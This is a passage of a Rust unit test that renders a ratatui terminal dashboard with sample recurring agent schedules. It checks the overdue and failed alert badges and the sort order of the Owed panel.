                last_how: Some("ended".into()),
                stopped: false,
                needs_review: false,
            },
            kernel::agent::Schedule {
                sub: "s2".into(),
                by: "2222bbbb".repeat(8),
                label: Some("late-sweeper".into()),
                filter: Some("{}".into()),
                every: Some(600_000),
                next: Some(now - 120_000),
                last_fired: Some(now - 720_000),
                last_how: Some("ended".into()),
                stopped: false,
                needs_review: false,
            },
            kernel::agent::Schedule {
                sub: "s3".into(),
                by: "3333cccc".repeat(8),
                label: Some("broken-audit".into()),
                filter: None,
                every: Some(1_800_000),
                next: Some(now + 1_200_000),
                last_fired: Some(now - 600_000),
                last_how: Some("failed".into()),
                stopped: false,
                needs_review: false,
            },
        ];

        let mut terminal = Terminal::new(ratatui::backend::TestBackend::new(130, 24)).unwrap();
        terminal.draw(|f| draw(f, &mut app)).unwrap();
        let screen = |t: &Terminal<ratatui::backend::TestBackend>| -> String {
            let b = t.backend().buffer();
            (0..b.area.height)
                .map(|y| (0..b.area.width).map(|x| b[(x, y)].symbol()).collect::<String>())
                .collect::<Vec<_>>()
                .join("\n")
        };
        let main_view = screen(&terminal);
        assert!(main_view.contains("▲ 2 owed"), "expected top-strip owed alert badge:\n{main_view}");
        assert!(main_view.contains("/owed"), "expected /owed hint when schedules exist:\n{main_view}");

        // Open the Owed panel and verify attention rows sort before healthy rows.
        app.panel = Some(details::Panel::new(details::View::Owed));
        terminal.draw(|f| draw(f, &mut app)).unwrap();
        let panel_view = screen(&terminal);
        assert!(panel_view.contains("OWED  ·  3 repeating  ·  ▲ 2 need attention"), "{panel_view}");
        assert!(panel_view.contains("broken-audit 3333cccc") && panel_view.contains("! FAILED"), "{panel_view}");
        assert!(panel_view.contains("late-sweeper 2222bbbb") && panel_view.contains("▲ OVERDUE 2m"), "{panel_view}");
        assert!(panel_view.contains("healthy-bot 1111aaaa") && panel_view.contains("✓ ok"), "{panel_view}");
        let pos_failed = panel_view.find("broken-audit").unwrap();
        let pos_overdue = panel_view.find("late-sweeper").unwrap();
        let pos_healthy = panel_view.find("healthy-bot").unwrap();
        assert!(pos_failed < pos_overdue && pos_overdue < pos_healthy, "expected failed -> overdue -> healthy sort order:\n{panel_view}");

        // When only healthy schedules remain, the top-strip owed alert badge disappears.
        app.panel = None;
        app.snap.schedules.retain(|s| s.sub == "s1");
        terminal.draw(|f| draw(f, &mut app)).unwrap();
        let quiet_view = screen(&terminal);
        assert!(!quiet_view.contains("▲") && quiet_view.contains("/owed"), "healthy schedules should keep /owed hint without an alert badge:\n{quiet_view}");
    }

}
